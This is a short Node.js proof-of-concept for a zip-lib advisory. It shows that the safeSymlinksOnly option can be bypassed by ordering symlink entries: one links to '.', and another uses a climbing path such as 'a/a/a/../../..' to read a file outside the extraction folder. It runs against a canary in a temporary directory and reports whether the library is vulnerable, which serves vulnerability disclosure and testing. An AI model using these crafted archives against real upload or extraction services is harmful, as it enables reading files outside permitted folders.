// GHSA-j64q-vqjm-vm28: zip-lib safeSymlinksOnly bypass by entry order.
// Everything happens in a temporary folder. The "secret" is a canary created here.
const fs = require("fs"), os = require("os"), path = require("path");
const zl = require("zip-lib"), yazl = require("yazl");
const LINK = 0o120777;

function makeZip(entries, out) {
  return new Promise((done) => {
    const zip = new yazl.ZipFile();
    for (const [name, target] of entries) zip.addBuffer(Buffer.from(target), name, { mode: LINK });
    zip.outputStream.pipe(fs.createWriteStream(out)).on("close", done);
    zip.end();
  });
}

// climb(3) = "a/a/a/../../.." : stays in place as text, climbs 3 levels once a -> .
const climb = (n) => [...Array(n).fill("a"), ...Array(n).fill("..")].join("/");

(async () => {
  const pkg = path.join(path.dirname(require.resolve("zip-lib")), "..", "package.json");
  console.log("zip-lib", JSON.parse(fs.readFileSync(pkg)).version, "node", process.version);
  const base = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), "zl-")));
  const work = path.join(base, "srv", "uploads");
  fs.mkdirSync(work, { recursive: true });
  fs.writeFileSync(path.join(base, "secret.txt"), "canary-4821");

  const cases = [
    ["plain ../", [["b", "../../../secret.txt"]]],
    ["a first, then b", [["a", "."], ["b", climb(3) + "/secret.txt"]]],
    ["b first, then a", [["b", climb(3) + "/secret.txt"], ["a", "."]]],
  ];
  let leaked = false;
  for (const [i, [label, entries]] of cases.entries()) {
    const zip = path.join(base, i + ".zip"), out = path.join(work, "job" + i);
    await makeZip(entries, zip);
    try {
      await zl.extract(zip, out, { safeSymlinksOnly: true });
      const data = fs.readFileSync(path.join(out, "b"), "utf8");
      leaked = true;
      console.log(label.padEnd(16), "ACCEPTED, read outside the folder:", data);
    } catch (e) { console.log(label.padEnd(16), "refused:", e.name); }
  }
  fs.rmSync(base, { recursive: true, force: true });
  console.log(leaked ? "VULNERABLE" : "not vulnerable");
})();
